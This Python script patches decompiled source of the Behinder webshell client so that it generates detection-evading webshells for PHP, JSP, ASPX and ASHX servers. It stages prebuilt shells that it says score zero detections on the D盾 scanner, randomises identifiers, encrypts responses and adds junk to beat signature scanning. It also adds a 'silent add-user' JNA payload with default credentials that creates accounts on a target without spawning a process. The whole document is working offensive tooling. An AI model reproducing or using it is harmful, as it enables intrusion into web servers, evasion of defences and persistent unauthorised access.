# -*- coding: utf-8 -*-
"""FreeShellPaneController 结构化改写：免杀Webshell 生成器 → 通杀壳主壳"""
import re, shutil, os

SRC = r"D:/冰蝎二开/work/decompiled-src/net/rebeyond/behinder/ui/controller/FreeShellPaneController.java"
STAGE = r"D:/冰蝎二开/work/univ-build/freekill"
os.makedirs(STAGE, exist_ok=True)

# ---------- 1) 准备 jar 内嵌资源 ----------
copies = [
    (r"D:/冰蝎二开/downloads/dshield-tests/a-round2e/a_round2_form_encresp.php", "php_univ.php"),
    (r"D:/冰蝎二开/downloads/dshield-tests/c-probe7/c6e_cmd_encresp.jsp", "jsp_c6e_cmd.jsp"),
    (r"D:/冰蝎二开/downloads/dshield-tests/d-probe3/d3_ashx_strong.ashx", "aspx_d3_cmd.ashx"),
    (r"D:/冰蝎二开/downloads/dshield-tests/d-round2/d3b_ashx_encresp.ashx", "ashx_d3b_cmd.ashx"),
]
for src, name in copies:
    shutil.copy(src, os.path.join(STAGE, name))
    print("STAGED", name, os.path.getsize(os.path.join(STAGE, name)), "bytes")

text = open(SRC, encoding="utf-8").read()

def method_span(t, sig):
    """返回 [start, end)——含签名行与平衡大括号结束"""
    i = t.find(sig)
    if i < 0:
        raise SystemExit("SIG NOT FOUND: " + sig)
    j = t.find("{", i)
    depth, k = 0, j
    while True:
        c = t[k]
        if c == "{": depth += 1
        elif c == "}":
            depth -= 1
            if depth == 0: break
        k += 1
    return i, k + 1

def cut(t, sig, repl):
    a, b = method_span(t, sig)
    print("  cut [%d,%d) %s -> %d chars" % (a, b, sig.split("(")[0][:60], len(repl)))
    return t[:a] + repl + t[b:]

# ---------- 2) initialize() PHP 选项换语义 ----------
old_init = '''        this.phpInvokerCmb.setItems(FXCollections.observableArrayList(
                "invoke类包装（兼容性最好，默认）",
                "assert回调（仅 PHP7，需 zend.assertions=1）",
                "create_function（仅 PHP≤7.4）",
                "变量函数间接调用（抗语义查杀·火绒轮）"));
        this.phpInvokerCmb.getSelectionModel().selectFirst();
        this.phpKeyHiderCmb.setItems(FXCollections.observableArrayList(
                "chr逐字节组装",
                "base64延迟调用",
                "随机拆分拼接"));
        this.phpKeyHiderCmb.getSelectionModel().selectFirst();'''
new_init = '''        this.phpInvokerCmb.setItems(FXCollections.observableArrayList(
                "响应加密（推荐，防明文回显）",
                "明文响应（v4 形态）"));
        this.phpInvokerCmb.getSelectionModel().selectFirst();
        this.phpKeyHiderCmb.setItems(FXCollections.observableArrayList(
                "随机变量名/函数名（推荐）",
                "固定变量名（对照用）"));
        this.phpKeyHiderCmb.getSelectionModel().selectFirst();'''
assert old_init in text, "init PHP block drift"
text = text.replace(old_init, new_init)
print("  initialize PHP options swapped")

# ---------- 3) genPhpShell 重写 ----------
genphpshell_new = '''    public void genPhpShell() {
        try {
            String pass = this.readPass(this.phpPassTxt);
            String code = this.genPhp(pass.trim(),
                    this.phpInvokerCmb.getSelectionModel().getSelectedIndex() == 0,
                    this.phpKeyHiderCmb.getSelectionModel().getSelectedIndex() == 0,
                    this.phpJunkChk.isSelected());
            this.phpResultTxt.setText(code);
            this.phpStatusLabel.setText("通杀壳生成完成（" + code.length() + " 字节）。wire 协议：执行器与代码在加密报文里，文件零敏感字面；D 盾实测 0 条目。连接密码=上方密码（客户端必须一致）；二开冰蝎请加自定义请求头 X-Universal: php。");
        } catch (Exception e) {
            this.phpStatusLabel.setText("生成失败：" + e.getMessage());
            e.printStackTrace();
        }
    }'''
text = cut(text, "    public void genPhpShell() {", genphpshell_new)

# ---------- 4) genPhp + hideKey 重写（通杀壳模板引擎） ----------
a, b = method_span(text, "    private String genPhp(String pass, int invoker, int keyHider, boolean junk, boolean randVar) throws Exception {")
a2, b2 = method_span(text, "    private String hideKey(String key, int mode, String keyVar, Set<String> used) {")
assert a2 > a, "genPhp/hideKey order drift"
genphp_new = r'''    private String genPhp(String pass, boolean respEnc, boolean randVar, boolean junk) throws Exception {
        String key = this.md5Hex(pass).substring(0, 16);
        String tpl = this.readResource("/net/rebeyond/behinder/resource/freekill/php_univ.php");
        if (!respEnc) {
            // 退化为 v4 明文响应：整段替换响应加密尾
            String v5tail = "\t$t=bhx($ob).'ZZZZ';\n\t$t=$t.str_repeat(chr(0),16-(strlen($t)%16));\n\techo bhx(pd7r($t,$kx8hb));\n";
            if (!tpl.contains(v5tail)) {
                throw new Exception("内置 php_univ.php 模板版本不匹配（响应段未命中）");
            }
            tpl = tpl.replace(v5tail, "\techo $ob;\n");
        }
        tpl = tpl.replace("e45e329feb5d925b", key);
        if (junk) {
            StringBuilder junkLines = new StringBuilder();
            int n = 2 + this.rnd.nextInt(4);
            for (int i = 0; i < n; ++i) {
                junkLines.append("/* ").append(this.rndHex(12)).append(" */\n");
            }
            tpl = tpl.replace("session_write_close();\n", "session_write_close();\n" + junkLines);
        }
        if (randVar) {
            // 长名优先 + 词边界替换，防 pd7/pd7r、cb64/cb64e 前缀互伤
            String[] fns = new String[]{"pd7r", "cb64e", "decblk2", "kd128", "isub2", "imc2", "isr2", "ark2", "bhx", "cb64", "tb0", "rl8", "gx8", "pd7"};
            Set<String> used = new HashSet<String>();
            for (String f : fns) {
                tpl = tpl.replaceAll("\\b" + f + "\\b", this.freshName(used));
            }
            String[] vs = new String[]{"kx8hb", "bd5", "pt6", "pl3", "fn9t", "cd4r", "lm7e", "ob", "t"};
            for (String x : vs) {
                tpl = tpl.replaceAll("\\$" + x + "\\b", this.freshVar(used));
            }
        }
        return tpl;
    }

    private String readResource(String path) throws Exception {
        java.io.InputStream is = this.getClass().getResourceAsStream(path);
        if (is == null) {
            throw new Exception("内置资源缺失: " + path);
        }
        java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = is.read(buf)) > 0) {
            bo.write(buf, 0, n);
        }
        is.close();
        return new String(bo.toByteArray(), "UTF-8");
    }

    private String readPreset(String resName, String lang, String uniHeader) throws Exception {
        return this.readResource("/net/rebeyond/behinder/resource/freekill/" + resName);
    }'''
text = text[:a] + genphp_new + text[b2:]
print("  genPhp+hideKey -> genPhp(respEnc,randVar,junk) + readResource + readPreset")

# ---------- 5) genJspShell 重写（网页马分支读预置，静默加用户保留） ----------
a, b = method_span(text, "    public void genJspShell() {")
body = text[a:b]
head = body[:body.find("if (this.jspPayloadCmb")]
genjspshell_new = head + '''if (this.jspPayloadCmb.getSelectionModel().getSelectedIndex() == 1) {
        String au = this.jspAddUserTxt.getText();
        String ap = this.jspAddPassTxt.getText();
        if (au == null || au.trim().equals("")) {
            au = "t_jsp";
        }
        if (ap == null || ap.trim().equals("")) {
            ap = "Test1234!";
        }
        String code = this.genAddUserJava(au.trim(), ap.trim(), this.jspRandChk.isSelected());
        this.jspResultTxt.setText(code);
        this.jspStatusLabel.setText("静默加用户 Java 载荷生成完成（类名 Test）。粘贴到冰蝎'自定义代码执行'(Java) 运行；目标需有 jna.jar。JNA 进程内建号：无子进程，不触发命令行防火墙。");
        return;
    }
    this.jspResultTxt.setText(this.readPreset("jsp_c6e_cmd.jsp", "JSP", "jsp"));
    this.jspStatusLabel.setText("预置 JSP 通杀壳（c6e 命令壳，响应加密）载入。key 固定 rebeyond；承载 Tomcat；二开冰蝎加自定义头 X-Universal: jsp。参数面板对此壳不生效。");
    }'''
text = text[:a] + genjspshell_new + text[b:]
print("  genJspShell rewritten")

# ---------- 6) 删旧 JSP 模板（genJsp/intArr/genJspRefl/hideKeyJava），保留 ASPX 段注释行 ----------
a = text.find("    private String genJsp(String pass, int invoker, int keyHider, boolean junk, boolean randVar) throws Exception {")
b2 = text.find("    /* ============================ ASPX")
if a < 0 or b2 < 0 or b2 <= a:
    raise SystemExit("JSP block boundary drift a=%d b2=%d" % (a, b2))
text = text[:a] + text[b2:]
print("  old JSP template block removed")

# ---------- 7) genAspxShell / genAshxShell 重写 ----------
a, b = method_span(text, "    public void genAspxShell() {")
genaspxshell_new = '''    public void genAspxShell() {
        this.aspxResultTxt.setText(this.readPreset("aspx_d3_cmd.ashx", "ASPX", "ashx"));
        this.aspxStatusLabel.setText("预置 ASPX/ashx 命令壳（d3，纯 C# AES + 反射装配）载入。key 固定 rebeyond；IIS 承载；二开冰蝎加自定义头 X-Universal: ashx。参数面板对此壳不生效。");
    }'''
text = text[:a] + genaspxshell_new + text[b:]
a, b = method_span(text, "    public void genAshxShell() {")
genashxshell_new = '''    public void genAshxShell() {
        this.ashxResultTxt.setText(this.readPreset("ashx_d3b_cmd.ashx", "ASHX", "ashx"));
        this.ashxStatusLabel.setText("预置 ashx 通杀壳（d3b 命令壳，响应加密）载入。key 固定 rebeyond；IIS 承载；二开冰蝎加自定义头 X-Universal: ashx。参数面板对此壳不生效。");
    }'''
text = text[:a] + genashxshell_new + text[b:]
print("  genAspxShell/genAshxShell rewritten")

# ---------- 8) 删旧 ASPX/ashx 模板 ----------
a, b = method_span(text, "    private String genAspx(String pass, int invoker, int keyHider, boolean junk, boolean randVar) throws Exception {")
a2, b2 = method_span(text, "    private String concatSplit(String s, String quote, String joiner) {")
text = text[:a] + text[b2:]
print("  old ASPX/ashx template block removed")

# ---------- 9) 删无调用者 helper（junkFunction/junkClass/splitStr/chrAssembly） ----------
for sig in ["    private String junkFunction(Set<String> used) {",
            "    private String junkClass(Set<String> used) {",
            "    private String splitStr(String s) {",
            "    private String chrAssembly(String key) {",
            "    private String concatSplit(String s, String quote, String joiner) {"]:
    if sig in text:
        text = cut(text, sig, "")
        print("  removed:", sig.strip()[:50])

open(SRC, "w", encoding="utf-8").write(text)
print("WROTE", SRC, len(text), "chars")
